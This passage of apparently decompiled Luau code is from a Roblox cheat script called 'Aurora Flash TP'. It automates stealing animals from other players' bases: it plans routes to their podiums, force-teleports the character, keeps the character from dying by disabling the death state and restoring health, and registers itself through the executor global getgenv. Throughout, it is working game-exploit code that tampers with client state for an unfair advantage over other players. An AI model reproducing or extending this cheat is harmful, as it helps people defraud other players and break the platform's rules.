			local vec = Vector3.new(((math.abs(rightVector.X) * pos.X) + (math.abs(upVector.X) * pos.Y)) + (math.abs(lookVector.X) * pos.Z), ((math.abs(rightVector.Y) * pos.X) + (math.abs(upVector.Y) * pos.Y)) + (math.abs(lookVector.Y) * pos.Z), ((math.abs(rightVector.Z) * pos.X) + (math.abs(upVector.Z) * pos.Y)) + (math.abs(lookVector.Z) * pos.Z))
			upVector, pos = math.abs(toObjectSpace.X) + vec.X, math.abs(toObjectSpace.Z) + vec.Z
			maxVal, minVal = math.max(maxVal, math.sqrt((upVector * upVector) + (pos * pos))), math.min(minVal, toObjectSpace.Y - vec.Y)
			maxVal2 = math.max(maxVal2, toObjectSpace.Y + vec.Y)
		else
		end
	end
	maxVal += S.BODY_MARGIN
	minVal += S.BODY_MARGIN
	maxVal2 += (arg and 0.05) or S.BODY_MARGIN
	return {Size = Vector3.new(maxVal * 2, maxVal2 - minVal, maxVal * 2), Offset = Vector3.new(0, (maxVal2 + minVal) * 0.5, 0)}
end

function S.PathAvoidsKiosks(arg, arg2)
	for key, item in S.Kiosks do
		local localPoint, localPoint2 = item.Frame:PointToObjectSpace(arg), item.Frame:PointToObjectSpace(arg2)
		if math.abs(localPoint.X) <= (item.Size.X * 0.5) then
			if math.abs(localPoint.Z) <= (item.Size.Z * 0.5) then
				continue
			end
		end
		local maxVal, minVal = 0, 1
		for i = 1, 2, 1 do
			local v1, v2, maxVal2 = ((i == 1) and localPoint.X) or localPoint.Z, ((i == 1) and (localPoint2.X - localPoint.X)) or (localPoint2.Z - localPoint.Z), math.max(0.5, ((((i == 1) and item.Size.X) or item.Size.Z) * 0.5) - S.KIOSK_SLACK)
			if math.abs(v2) < 0.0001 then
				key = maxVal
				if math.abs(v1) > maxVal2 then
					maxVal = 2
					break
				end
				maxVal = key
			else
				local v3, v4 = (-maxVal2 - v1) / v2, (maxVal2 - v1) / v2
				maxVal, minVal = math.max(maxVal, math.min(v3, v4)), math.min(minVal, math.max(v3, v4))
				if maxVal > minVal then
					break
				end
			end
		end
		if maxVal <= minVal then
			return false
		end
	end
	return true
end

function S.CanMoveTo(arg, arg2, part)
	local pos, hit = S.IsSpotFree(arg, part)
	if not (pos) then
		return false, hit
	end
	pos = arg2 - arg
	if pos.Magnitude >= 0.001 then
		hit = Workspace:Blockcast(CFrame.new(arg + part.Offset), part.Size, pos, S.RayParams)
		if hit then
			return false, hit.Instance
		end
	end
	return S.IsSpotFree(arg2, part)
end

function S.ProtectRigFromDeath(inst)
	local list = {}
	S.RestoreHumanoid()
	local humanoid = inst and (inst:FindFirstChildWhichIsA("Humanoid"))
	list[1] = humanoid
	if not list[1] or not S.Running then
		return
	end
	S.RigHumanoid = list[1]
	S.RigBreakJoints = list[1].BreakJointsOnDeath
	list[1].BreakJointsOnDeath = false
	pcall(list[1].SetStateEnabled, list[1], Enum.HumanoidStateType.Dead, false)
	local list2 = {}
	for key, item in inst:GetDescendants() do
		if item:IsA("AnimationConstraint") then
			list2[item] = ((item.MaxTorque > 0) and item.MaxTorque) or 3000
		end
	end
	list[3] = function()
		local humanoid2 = list[1]
		if humanoid2.Health <= 0 then
			local humanoid3, v1 = list[1], list[1]
			humanoid3.Health = v1.MaxHealth
		end
		for key2, item2 in list2 do
			if key2.Parent then
				key2.Enabled = true
				if key2.MaxTorque <= 0 then
					key2.MaxTorque = item2
				end
			end
		end
		humanoid2 = list[1]
		local state = humanoid2:GetState()
		if ((state == Enum.HumanoidStateType.Dead) or (state == Enum.HumanoidStateType.Physics)) or (state == Enum.HumanoidStateType.FallingDown) then
			humanoid2 = list[1]
			humanoid2:ChangeState(Enum.HumanoidStateType.GettingUp)
			local humanoid4 = list[1]
			humanoid4:ChangeState(Enum.HumanoidStateType.Running)
		end
	end
	local v2, v3 = function()
		return list[1].Health <= 0 or list[1]:GetState() == Enum.HumanoidStateType.Dead
	end, 0
	list[2] = v2
	list[4] = v3
	local v4 = function()
		if list[1].Parent and list[2]() and os.clock() - list[4] >= 0.05 then
			list[4] = os.clock()
			list[3]()
		end
	end
	list[5] = v4
	S.RigConnections[#S.RigConnections + 1] = RunService.Heartbeat:Connect(list[5])
	S.RigConnections[#S.RigConnections + 1] = list[1].HealthChanged:Connect(function(health)
		if health <= 0 then
			list[5]()
		end
	end)
	S.RigConnections[#S.RigConnections + 1] = list[1].StateChanged:Connect(function(_, state)
		if state == Enum.HumanoidStateType.Dead then
			list[5]()
		end
	end)
end

function S.PreBlockLoop(entry, interval, callback)
	while true do
		local v1 = entry.Alive and S.Running
		if not v1 then
			break
		end
		if interval <= 0 then
			RunService.Heartbeat:Wait()
		else
			task.wait(interval)
		end
		if entry.Alive then
			if not S.Running then
				break
			end
		else
			break
		end
		local ok, result = pcall(callback)
		if not (ok) then
			S.Log("Flash Block loop error", result)
		end
	end
end

function S.GetTargets()
	if not (Workspace:FindFirstChild("Plots")) then
		return {}
	end
	local list = {}
	for key, item in S.ScanAnimals() do
		local v1, animalPodiums = S.GetPlotOwner(key), key:FindFirstChild("AnimalPodiums")
		if (v1 ~= nil) and animalPodiums then
			local tbl, tbl2 = #animalPodiums:GetChildren(), S.PlotCache[key]
			if (if tbl2 then tbl2.Count ~= tbl else not tbl2) or (tbl2.Podiums ~= animalPodiums) then
				tbl2 = {
					Count = tbl,
					Podiums = animalPodiums,
					Bands = S.GetPodiumBands(animalPodiums),
					Frame = S.GetPlotFrame(key),
					Interiors = {},
					Slots = {},
				}
				S.PlotCache[key] = tbl2
			else
			end
			local bands, frame, interiors = tbl2.Bands, tbl2.Frame, tbl2.Interiors
			for key2, item2 in item do
				tbl = tbl2.Slots[key2]
				if if tbl then tbl.Podium.Parent ~= animalPodiums else not tbl then
					local firstChild = animalPodiums:FindFirstChild(tostring(key2))
					tbl = (firstChild and {Podium = firstChild, Spot = firstChild:GetPivot().Position}) or nil
					tbl2.Slots[key2] = tbl
				else
				end
				local podium = ((#bands > 0) and tbl) and tbl.Podium
				if podium then
					local spot = tbl.Spot
					local v2, v3, v4 = S.GetFloorBand(spot.Y, bands)
					local v5 = bands[v4]
					local v6 = bands[v4 + 1] or (v5 + S.FLOOR_HEIGHT)
					local v7 = interiors[v4] or S.GetFloorInterior(animalPodiums, frame, v5, v6)
					if not (v7) then
						continue
					end
					interiors[v4] = v7
					list[#list + 1] = {
						Name = item2.Name,
						Income = item2.Income,
						Podium = spot,
						PodiumModel = podium,
						Low = v5,
						High = v6,
						Owner = tostring(v1),
						Frame = frame,
						Floor = v4,
						EntryFloor = v4,
						Model = key,
						Interior = v7,
						Slot = tonumber(key2),
						Mutation = item2.Mutation,
						Order = tonumber(key:GetAttribute("Order")),
						Carried = item2.Stolen,
						Rarity = item2.Rarity,
						Price = item2.Price,
						Pad = true,
					}
				end
			end
		end
	end
	table.sort(list, function(arg, arg2)
		local v8, v9 = S.RarityRank(arg.Rarity), S.RarityRank(arg2.Rarity)
		if v8 ~= v9 then
			return v8 > v9
		end
		if arg.Price ~= arg2.Price then
			return arg.Price > arg2.Price
		end
		return arg.Income > arg2.Income
	end)
	return list
end

function S.FinishAutoGrab(arg, arg2)
	local list = {}
	list[1] = arg2
	if arg.Closed then
		return
	end
	arg.Closed = true
	S.Log("AutoGrab finish", S.Grab.Name, list[1])
	for key, item in ipairs(arg.Connections) do
		item:Disconnect()
	end
	table.clear(arg.Connections)
	if arg.Prompt then
		S.BusyPrompts[arg.Prompt] = nil
	end
	if S.Session == arg then
		S.Session = nil
		S.Grab.Enabled = false
		S.Grab.Active = false
		S.Grab.GummyRemaining = 0
		S.Grab.RagdollRemaining = 0
		S.Grab.Status = list[1]
		task.delay(2.5, function()
			if not S.Session and S.Grab.Status == list[1] then
				S.Grab.Status = "Idle"
			end
		end)
	end
end

function S.PushOutOfKiosks(pos)
	local pos2 = pos
	for i = 1, 3, 1 do
		i = false
		for key, item in S.Kiosks do
			local localPoint, v1, v2 = item.Frame:PointToObjectSpace(pos2), item.Size.X * 0.5, item.Size.Z * 0.5
			local v3, v4 = (v1 + (S.BODY_WIDTH * 0.5)) + 1, (v2 + (S.BODY_WIDTH * 0.5)) + 1
			if (math.abs(localPoint.X) <= v1) and (math.abs(localPoint.Z) <= v2) then
			else
				if math.abs(localPoint.X) < v3 then
					if math.abs(localPoint.Z) < v4 then
						key = if (v3 - math.abs(localPoint.X)) < (v4 - math.abs(localPoint.Z)) then Vector3.new(math.sign(localPoint.X) * v3, localPoint.Y, localPoint.Z) else Vector3.new(localPoint.X, localPoint.Y, math.sign(localPoint.Z) * v4)
						local pointToWorldSpace, v5 = item.Frame:PointToWorldSpace(key), true
						pos2, i = pointToWorldSpace, v5
					else
					end
				else
				end
			end
		end
		if not i then
			break
		end
	end
	return Vector3.new(pos2.X, pos.Y, pos2.Z)
end

function S.GetCurrentTarget()
	local target = if S.Session then if S.Session.Closed then nil else S.Session.Target else nil
	return target
end

function S.WalkTo(arg, arg2, arg3)
	local list = {}
	local character = LocalPlayer.Character
	local primaryPart, humanoid = character and character.PrimaryPart, character and (character:FindFirstChildWhichIsA("Humanoid"))
	if if primaryPart then not humanoid else not primaryPart then
		local pack = table.pack(S.CharacterStatus())
		return S.Fail("WalkTo: no root/humanoid", unpackn(pack))
	end
	S.SetCharacterFilter(character, primaryPart)
	local v1 = S.GetCharacterBox(character, primaryPart)
	list[1] = v1
	local v2 = humanoid.HipHeight + (primaryPart.Size.Y * 0.5)
	list[2] = v2
	S.Log("WalkTo start", "goal", arg, "dist=" .. (arg - primaryPart.Position).Magnitude, "volume", list[1].Size, S.CharacterStatus())
	local v3, v4 = S.IsSpotFree(arg, list[1])
	if not (v3) then
		return S.Fail("WalkTo: goal occupied", "by", v4)
	end
	local v5, list2 = function(reached)
		S.LogPlannerStats()
		local reason
		if not reached then
			if not S.Running then
				reason = "stopped"
			elseif LocalPlayer.Character ~= character or humanoid.Health <= 0 then
				reason = "character died during the route"
			end
		end
		return reached, reason
	end, {}
	list[3] = list2
	v4, v3 = function(from, to, isLast)
		return S.CheckPathLastThreeStuds(from, to, list[1], isLast)
	end, function(from, goal)
		return S.IsSegmentWalkable(from, goal, list[1], list[2], list[3])
	end
	for i = 1, 3, 1 do
		if ((if S.Running then LocalPlayer.Character ~= character else not S.Running) or (humanoid.Health <= 0)) or (os.clock() >= arg2) then
			S.Fail("WalkTo: aborted before plan " .. i, "running=" .. tostring(S.Running), "timeLeft=" .. (arg2 - os.clock()), S.CharacterStatus())
			break
		end
		S.StopMoving()
		local tbl, list3 = {primaryPart.Position}, S.Crowd.List(character, list[1].Size.X * 0.5)
		list[3] = S.Crowd.Mark(list3, {primaryPart.Position, arg})
		local speed, v6 = v3(primaryPart.Position, arg)
		S.Log("WalkTo plan", i, "direct=" .. tostring(speed), "why=" .. tostring(v6), "characters=" .. #list3, "avoiding=" .. #list[3])
		if i > 1 then
			list3 = S.Route.Stats
			list3.Replans = list3.Replans + 1
		end
		if speed then
			tbl[2] = arg
		else
			i = S.Crowd.PadExit(arg)
			list3 = S.Route.Plan(primaryPart.Position, i, list[1], list[2], list[3], 40) or S.Route.Plan(primaryPart.Position, i, list[1], list[2], list[3], 90)
			if not list3 then
				S.Fail("WalkTo: no route", "from", primaryPart.Position, "to", arg)
				return (v5(false))
			end
			for key, item in list3 do
				tbl[#tbl + 1] = item
			end
			if ((i - arg) * Vector3.new(1, 0, 1)).Magnitude > 0.5 then
				tbl[#tbl + 1] = arg
			else
				tbl[#tbl] = arg
			end
		end
		list3, v6, i, speed = #tbl, true, false
		for i2 = 2, list3, 1 do
			local pos = tbl[i2 - 1]
			local vec, v7 = Vector3.new(tbl[i2].X, pos.Y, tbl[i2].Z), i
			if not (S.PathAvoidsKiosks(pos, vec)) then
				S.Log("WalkTo: route crosses kiosk", "segment=" .. i2, pos, vec)
				v6, i = false, true
				break
			end
			local clear, v8 = S.Crowd.Clear(pos, vec, list[3])
			if not (clear) then
				S.Log("WalkTo: route passes too close to character", "segment=" .. i2, pos, vec, "character", v8)
				v6, i = false, v7
				break
			end
			clear, v8 = v4(pos, vec, i2 == #tbl)
			if not clear then
				S.Log("WalkTo: route obstructed", "segment=" .. i2, pos, vec, "by", v8)
				v6, i, speed = false, v7, v8
				break
			end
		end
		if not v6 then
			list3 = S.Route.Stats
			list3.Obstructed = list3.Obstructed + 1
			if i then
				S.Fail("WalkTo: route crosses a no-go zone, replanning would repeat it")
				return (v5(false))
			end
			if speed then
				S.MarkBlocked(speed)
			end
			S.LastFail = "WalkTo: route blocked on every replan"
			task.wait(0.15)
			continue
		end
		if ((if S.Running then LocalPlayer.Character ~= character else not S.Running) or (humanoid.Health <= 0)) or (os.clock() >= arg2) then
			S.Fail("WalkTo: aborted after planning", "running=" .. tostring(S.Running), "timeLeft=" .. (arg2 - os.clock()), S.CharacterStatus())
			return (v5(false))
		end
		if not (S.IsSamePlace(primaryPart.Position, tbl[1])) then
			S.Log("WalkTo: position changed during planning", "planned", tbl[1], S.CharacterStatus())
			warn("[Aurora Flash TP] Position changed during route planning; recalculating")
			continue
		end
		if not (S.IsReadyToMove(primaryPart, humanoid)) then
			S.Log("WalkTo: waiting for network ownership and ground", "owner=" .. tostring(S.OwnsPart(primaryPart)), "floor=" .. humanoid.FloorMaterial.Name, S.CharacterStatus())
			while true do
				v6 = ((S.Running and (LocalPlayer.Character == character)) and (os.clock() < arg2)) and not S.IsReadyToMove(primaryPart, humanoid)
				if not v6 then
					break
				end
				S.StopMoving()
				RunService.Heartbeat:Wait()
			end
			if not (S.IsReadyToMove(primaryPart, humanoid)) then
				S.Fail("WalkTo: never got network ownership / ground", "owner=" .. tostring(S.OwnsPart(primaryPart)), S.CharacterStatus())
				return (v5(false))
			end
			if not (S.IsSamePlace(primaryPart.Position, tbl[1])) then
				S.Log("WalkTo: moved while waiting for ownership; replanning", S.CharacterStatus())
				continue
			end
		end
		speed = arg3 or S.Settings.Speed
		S.Log("WalkTo moving", "points=" .. #tbl, "speed=" .. speed, S.CharacterStatus())
		tbl[1] = primaryPart.Position
		i, v6 = pcall(S.FollowWaypoints, character, character:FindFirstChild("HumanoidRootPart"), humanoid, tbl, speed, arg2)
		S.StopMoving()
		if not i then
			S.Fail("WalkTo: move loop errored", v6)
			warn("[Aurora Flash TP] Path movement: " .. tostring(v6))
			return (v5(false))
		end
		if v6 then
			S.Log("WalkTo reached", S.CharacterStatus())
			return (v5(true))
		end
		S.Fail("WalkTo: died, stopped or timed out while moving", "running=" .. tostring(S.Running), S.CharacterStatus())
		if S.Running then
			if LocalPlayer.Character == character then
				task.wait(0.15)
			end
		end
	end
	S.StopMoving()
	S.Log("WalkTo gave up", S.LastFail)
	return (v5(false))
end

function S.RagdollTech_UseGiantPotion()
	if S.RagdollTech.Busy then
		return false
	elseif os.clock() < S.RagdollTech.ReadyAt then
		return false
	end
	if LocalPlayer:GetAttribute("GiantPotion") == nil then
		local character, backpack = LocalPlayer.Character, LocalPlayer:FindFirstChild("Backpack")
		local giant_Potion = (character and character:FindFirstChild("Giant Potion")) or (backpack and backpack:FindFirstChild("Giant Potion"))
		character = giant_Potion and (giant_Potion:GetAttribute("CooldownTime"))
		if giant_Potion then
			if type(character) == "number" then
				if character > 0 then
					return false
				end
			end
		else
			return false
		end
		if not (S.EquipTool(giant_Potion)) then
			return false
		end
		pcall(giant_Potion.Activate, giant_Potion)
		backpack = os.clock() + 1.5
		while true do
			giant_Potion = LocalPlayer:GetAttribute("GiantPotion") == nil
			if not (giant_Potion and (os.clock() < backpack)) then
				break
			end
			RunService.Heartbeat:Wait()
		end
		if LocalPlayer:GetAttribute("GiantPotion") == nil then
			return false
		end
	end
	local fakeRagdollEndTime, ragdollEndTime = LocalPlayer:GetAttribute("FakeRagdollEndTime"), LocalPlayer:GetAttribute("RagdollEndTime")
	if not (S.RagdollSelf()) then
		return false
	end
	local v1 = os.clock() + 1.5
	while os.clock() < v1 do
		local fakeRagdollEndTime2, ragdollEndTime2 = LocalPlayer:GetAttribute("FakeRagdollEndTime"), LocalPlayer:GetAttribute("RagdollEndTime")
		local v2 = (((fakeRagdollEndTime2 ~= fakeRagdollEndTime) and (type(fakeRagdollEndTime2) == "number")) and (fakeRagdollEndTime2 > 0)) or (((ragdollEndTime2 ~= ragdollEndTime) and (type(ragdollEndTime2) == "number")) and (ragdollEndTime2 > 0))
		if v2 then
			return true
		elseif LocalPlayer:GetAttribute("Ragdoll") == true then
			return true
		end
		RunService.Heartbeat:Wait()
	end
	return false
end

function S.GetFloorInterior(inst, arg, arg2, arg3)
	local vec, vec2, v1 = (Vector3.new(1 / 0, 0, 1 / 0)), Vector3.new(-1 / 0, 0, -1 / 0), 0
	for key, item in inst:GetChildren() do
		local ok, result = pcall(item.GetPivot, item)
		if ok then
			if result.Y >= arg2 then
				if result.Y < arg3 then
					item = arg:PointToObjectSpace(result.Position)
					local vec3, vec4, v2 = Vector3.new(math.min(vec.X, item.X), 0, math.min(vec.Z, item.Z)), Vector3.new(math.max(vec2.X, item.X), 0, math.max(vec2.Z, item.Z)), v1 + 1
					vec, vec2, v1 = vec3, vec4, v2
				else
				end
			else
			end
		else
		end
	end
	if v1 < 2 then
		return nil
	end
	return {Min = vec, Max = vec2}
end

function S.IsInStealHitbox(stealHitbox, pos)
	local plots, parent, inst = Workspace:FindFirstChild("Plots"), stealHitbox
	while parent and parent.Parent do
		if parent.Parent == plots then
			inst = parent
			break
		end
		parent = parent.Parent
	end
	stealHitbox = inst and (inst:FindFirstChild("StealHitbox"))
	if stealHitbox then
		if not (stealHitbox:IsA("BasePart")) then
			return true
		end
	else
		return true
	end
	plots = nil
	if pos then
		plots = pos
	else
		parent = S.GetMyRoot()
		if not parent then
			return false
		end
		plots = parent.Position
	end
	parent, pos = stealHitbox.CFrame:PointToObjectSpace(plots), stealHitbox.Size * 0.5
	return ((math.abs(parent.X) <= pos.X) and (math.abs(parent.Y) <= pos.Y)) and (math.abs(parent.Z) <= pos.Z)
end

function S.StopHub()
	S.Running = false
	S.AutoGrab.Stop()
	if S.StopUI then
		pcall(S.StopUI)
		S.StopUI = nil
	end
	if S.ScreenGui then
		S.ScreenGui:Destroy()
		S.ScreenGui = nil
	end
	if S.StealBar then
		S.StealBar:Destroy()
		S.StealBar = nil
	end
	for key, item in S.Connections do
		pcall(item.Disconnect, item)
	end
	table.clear(S.Connections)
	S.RemoveSupport()
	S.RestoreHumanoid()
	S.StopMoving()
	S.ReleaseJump()
	S.RestoreCamera()
	if LocalPlayer:GetAttribute("BackroomsEventSpeed") == S.BackroomsSpeed then
		LocalPlayer:SetAttribute("BackroomsEventSpeed", S.OldBackrooms)
	end
	if type(getgenv) == "function" then
		getgenv()[S.HUB_KEY] = nil
	end
end

function S.GetGummyRemaining()
	local v1 = S.GummyCharacter
	if v1 ~= LocalPlayer.Character then
		return 0
	end
	local max, v2 = math.max, S.GummyUntil - os.clock()
	return max(0, v2)
end

function S.EquipTool(inst, name)
	local character = LocalPlayer.Character
	local humanoid = character and (character:FindFirstChildWhichIsA("Humanoid"))
	if not (humanoid) then
		return false
	end
	if inst.Parent == character then
		return true
	end
	pcall(humanoid.EquipTool, humanoid, inst)
	humanoid = os.clock() + (name or S.EQUIP_TIMEOUT)
	while (inst.Parent ~= character) and (os.clock() <= humanoid) do
		task.wait(0.05)
	end
	if inst.Parent ~= character then
		name, humanoid = inst.Name, "parent=" .. tostring(inst.Parent)
		return S.Fail("EquipTool timed out", name, humanoid)
	end
	return true
end

function S.RunFlashTp(inst)
	S.LastFail = "none"
	local character = LocalPlayer.Character
	for i = 1, 3, 1 do
		S.Log("RunFlashTp attempt", i, (inst and ("picked " .. inst.Name)) or "best")
		local stealing, v1 = S.RunFlashAttempt(inst)
		S.Log("RunFlashTp attempt result", i, "completed=" .. tostring(stealing), "corrected=" .. tostring(v1), "last=" .. S.LastFail)
		if stealing then
			return true
		end
		stealing = LocalPlayer:GetAttribute("Stealing") or (LocalPlayer.Character and LocalPlayer.Character:GetAttribute("Stealing"))
		if stealing ~= nil then
			if stealing ~= false then
				S.Log("RunFlashTp: already stealing, counting as success", "stealing=" .. tostring(stealing), S.CharacterStatus())
				return true
			end
		end
		if v1 then
			if S.Running then
				if LocalPlayer.Character ~= character then
					return false
				end
			else
				return false
			end
		else
			return false
		end
		S.AutoGrab.Stop()
		S.StopMoving()
		S.RemoveSupport()
		if i < 3 then
			warn("[Aurora Flash TP] Position confirmation failed; recalculating route (" .. (i .. "/3)"))
		end
	end
	S.Fail("RunFlashTp: position recovery limit reached", "last=" .. S.LastFail)
	warn("[Aurora Flash TP] Position recovery limit reached")
	return false
end

function S.IsSegmentWalkable(pos, pos2, part, arg, vec)
	if math.abs(pos2.Y - pos.Y) > 0.5 then
		return false, "height"
	end
	if not (S.PathAvoidsKiosks(pos, pos2)) then
		return false, "kiosk"
	end
	local clear, pos3 = S.Crowd.Clear(pos, pos2, vec)
	if not (clear) then
		return false, "character " .. pos3.Name
	end
	vec = Vector3.new(pos2.X, pos.Y, pos2.Z)
	clear, pos2 = S.CheckPathLastThreeStuds(pos, vec, part, true)
	if not clear then
		return false, "blocked by " .. (if pos2 then (pos2:GetFullName()) else "?")
	end
	pos3 = vec - pos
	clear = math.max(1, math.ceil(pos3.Magnitude / math.max(1, part.Size.X * 0.5)))
	for i = 0, clear, 1 do
		part = (pos + (pos3 * (i / clear))) - Vector3.new(0, arg, 0)
		vec = Workspace:Raycast(part + Vector3.new(0, 0.5, 0), Vector3.new(0, -1, 0), S.RayParams)
		if vec then
			if vec.Normal.Y < 0.65 then
				return false, "no floor"
			end
		else
			return false, "no floor"
		end
	end
	return true
end

function S.FinishAtPodium(target)
	S.Log("FinishAtPodium", target.Name, "floor=" .. target.Floor, "entry=" .. target.EntryFloor, S.CharacterStatus())
	task.spawn(S.FindCarpetTool)
	if target.Pad then
		if S.IsOnTargetFloor(target) then
			S.Log("FinishAtPodium: landed on the podium pad")
			return true
		end
	end
	local clone
	if target.Pad then
		clone = table.clone(target)
		clone.Pad = nil
	else
		clone = target
	end
	if S.IsOnTargetFloor(clone) or not S.AirSnapToPodium(clone) then
		local character = os.clock() + 0.8
		while true do
			local v1 = S.Running and not S.IsOnTargetFloor(clone)
			if not (v1 and (os.clock() < character)) then
				break
			end
			RunService.Heartbeat:Wait()
		end
		if not (S.IsOnTargetFloor(clone)) then
			character = LocalPlayer.Character
			local primaryPart, humanoid = character and character.PrimaryPart, character and (character:FindFirstChildWhichIsA("Humanoid"))
			local hit, v2, v3, v4, v5 = primaryPart and Workspace:Raycast(primaryPart.Position, Vector3.new(0, -12, 0), S.RayParams), "low=" .. target.Low, "high=" .. target.High, "hip=" .. tostring(humanoid and humanoid.HipHeight), "rootSize=" .. tostring(primaryPart and primaryPart.Size)
			local v6, v7, v8, pack = "ground=" .. tostring(hit and hit.Instance:GetFullName()), "groundY=" .. tostring(hit and hit.Position.Y), "inPlot=" .. tostring((hit ~= nil) and hit.Instance:IsDescendantOf(target.Model)), table.pack(S.CharacterStatus())
			return S.Fail("FinishAtPodium: not landed on target floor", v2, v3, v4, v5, v6, v7, v8, unpackn(pack))
		end
		if not (S.AlignToPodium(target)) then
			character = LocalPlayer.Character
			local primaryPart2 = character and character.PrimaryPart
			if not (primaryPart2) then
				return S.Fail("FinishAtPodium: character gone before the forced snap")
			end
			S.FindCarpetTool()
			primaryPart2.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
			primaryPart2.CFrame = CFrame.new(target.Podium.X, primaryPart2.Position.Y, target.Podium.Z) * primaryPart2.CFrame.Rotation
			S.Log("FinishAtPodium: direct snap blocked, forced the snap under the podium", S.CharacterStatus())
		end
	end
	if target.Floor == target.EntryFloor then
		S.Log("FinishAtPodium: same floor as entry, no rise needed")
		return true
	end
	return S.RiseToCeiling(target)
end

function S.CanMoveWithMargin(arg, arg2, part)
	local v1, hit = S.CanMoveTo(arg, arg2, part)
	if v1 then
		if (arg2 - arg).Magnitude < 0.001 then
			return v1, hit
		end
	else
		return v1, hit
	end
	hit = Workspace:Blockcast(CFrame.new(arg + part.Offset), part.Size + Vector3.new(1, 0, 1), arg2 - arg, S.RayParams)
	if hit then
		return false, hit.Instance
	end
	return true, nil
end

function S.GetStandOptions(arg)
	local list = {}
	list[2] = arg
	local character = LocalPlayer.Character
	local primaryPart = character and character.PrimaryPart
	list[8] = primaryPart
	local humanoid, list2 = character and (character:FindFirstChildWhichIsA("Humanoid")), {}
	if not list[8] or not humanoid then
		return list2
	end
	S.SetCharacterFilter(character, list[8])
	local v1 = S.GetCharacterBox(character, list[8])
	list[5] = v1
	local v2 = humanoid.HipHeight + (list[8].Size.Y * 0.5)
	list[3] = v2
	local list3 = S.Crowd.List(character, list[5].Size.X * 0.5)
	list[4] = list3
	local v3 = (list[2].Order and list[2].Slot) and S.StandData[list[2].Order]
	if v3 then
		local insert, slot = function(slot)
			slot = tonumber(slot) or 1
			return if slot <= 10 then 1 elseif slot <= 18 then 2 else 3
		end, list[2].Slot
		list[6] = slot
		humanoid, character = list[2].Model:FindFirstChild("AnimalPodiums"), {}
		for v4 in v3 do
			if insert(v4) == insert(list[6]) then
				local magnitude = 0
				if v4 ~= list[6] then
					local firstChild = humanoid and humanoid:FindFirstChild(tostring(v4))
					magnitude = (firstChild and ((firstChild:GetPivot().Position - list[2].Podium) * Vector3.new(1, 0, 1)).Magnitude) or (1000 + math.abs(v4 - list[6]))
				else
				end
				character[#character + 1] = {Slot = v4, Gap = magnitude}
			end
		end
		table.sort(character, function(a, b)
			return a.Gap < b.Gap
		end)
		local list4, v5, v6, v7 = {}, 0, 0, 0
		list[1] = v5
		list[7] = v6
		list[9] = v7
		local v8 = function(entry, source)
			list[1] += 1
			local wanted, root = list[2], list[8]
			local at = wanted.Frame:PointToWorldSpace(Vector3.new(entry[1], 0, entry[2]))
			local hit = Workspace:Raycast(Vector3.new(at.X, root.Position.Y, at.Z), Vector3.new(0, -list[3] - 1.5, 0), S.RayParams)
			if not hit or hit.Normal.Y < 0.95 then
				return nil
			end
			local position = Vector3.new(at.X, hit.Position.Y + list[3], at.Z)
			if not S.IsSpotFree(position, list[5]) then
				return nil
			end
			for _, other in list[4] do
				if ((other.Root.Position - position) * Vector3.new(1, 0, 1)).Magnitude <= other.Reach then
					return nil
				end
			end
			local look = wanted.Frame:VectorToWorldSpace(Vector3.new(entry[3], entry[4], entry[5])).Unit
			if source.Slot == list[6] then
				list[7] += 1
			end
			local toPodium = (wanted.Podium - position) * Vector3.new(1, 0, 1)
			local flatLook = look * Vector3.new(1, 0, 1)
			if toPodium.Magnitude > 0.01 and flatLook.Magnitude > 0.01 and toPodium.Unit:Dot(flatLook.Unit) > 0.98 then
				list[9] += 1
			end
			return {
				Position = position,
				Look = look,
				Jump = entry[6] or 0,
				Slot = source.Slot,
				Distance = ((position - root.Position) * Vector3.new(1, 0, 1)).Magnitude,
			}
		end
		local function v9(arg2)
			if S.StandMode.Nearest then
				for key, item in arg2 do
					for key2, item2 in v3[item.Slot] do
						key = v8(item2, item)
						if key then
							list4[#list4 + 1] = key
						end
					end
				end
			else
				for key3, item3 in arg2 do
					if #list4 >= S.MAX_STANDS then
						break
					end
					for key4, item4 in v3[item3.Slot] do
						key3 = v8(item4, item3)
						if key3 then
							list4[#list4 + 1] = key3
						end
					end
				end
			end
		end
		local list5, list6 = {}, {}
		for key5, item5 in character do
			insert, key5 = table.insert, if item5.Slot == list[6] then list5 else list6
			insert(key5, item5)
		end
		v9(list5)
		if #list4 == 0 then
			v9(list6)
		end
		table.sort(list4, function(a, b)
			return a.Distance < b.Distance
		end)
		for key6, item6 in list4 do
			if #list2 >= S.MAX_STANDS then
				break
			end
			list5 = false
			if S.StandMode.Nearest then
				for key7, item7 in list2 do
					if ((item7.Position - item6.Position) * Vector3.new(1, 0, 1)).Magnitude < 10 then
						list5 = true
						break
					end
				end
				if not list5 then
					list2[#list2 + 1] = item6
				end
			else
				list2[#list2 + 1] = item6
			end
		end
		S.Log("StandOptions baked", list[2].Name, "order=" .. tostring(list[2].Order), "slot=" .. list[6], "own=" .. list[7], "borrowed=" .. (#list4 - list[7]), "tried=" .. list[1], "straight=" .. list[9], "sources=" .. #character)
		return list2
	end
	S.Log("StandOptions: no baked stands", list[2].Name, "order=" .. tostring(list[2].Order), "slot=" .. tostring(list[2].Slot))
	return list2
end

function S.HasStealPrompt(spawn)
	local base = spawn.PodiumModel and spawn.PodiumModel:FindFirstChild("Base")
	spawn = base and (base:FindFirstChild("Spawn"))
	base = spawn and (spawn:FindFirstChild("PromptAttachment"))
	spawn = base and (base:FindFirstChildWhichIsA("ProximityPrompt"))
	return ((spawn and (spawn.ActionText == "Steal")) and spawn) or nil
end

function S.GetOtherCharacters(arg)
	local list = {}
	for key, item in Workspace:GetChildren() do
		if item ~= arg then
			if item:IsA("Model") then
				if item:FindFirstChildWhichIsA("Humanoid") then
					list[#list + 1] = item
				end
			end
		end
	end
	for key2, item2 in Players:GetPlayers() do
		key2 = item2.Character
		if key2 then
			if key2 ~= arg then
				if not (table.find(list, key2)) then
					list[#list + 1] = key2
				end
			end
		end
	end
	return list
end

function S.GetPlotOwner(surfaceGui)
	local plotSign = surfaceGui:FindFirstChild("PlotSign")
	surfaceGui = plotSign and (plotSign:FindFirstChildWhichIsA("SurfaceGui"))
	plotSign = surfaceGui and (surfaceGui:FindFirstChildWhichIsA("TextLabel", true))
	surfaceGui = plotSign and string.match(plotSign.Text, "^(.+)'s Base$")
	if not surfaceGui then
		return nil
	end
	for key, item in Players:GetPlayers() do
		if item.DisplayName == surfaceGui then
			return item.Name
		elseif item.Name == surfaceGui then
			return item.Name
		end
	end
	return surfaceGui
end

function S.TrackBlockTools()
	local v1 = LocalPlayer:GetAttribute("BlockTools") == true
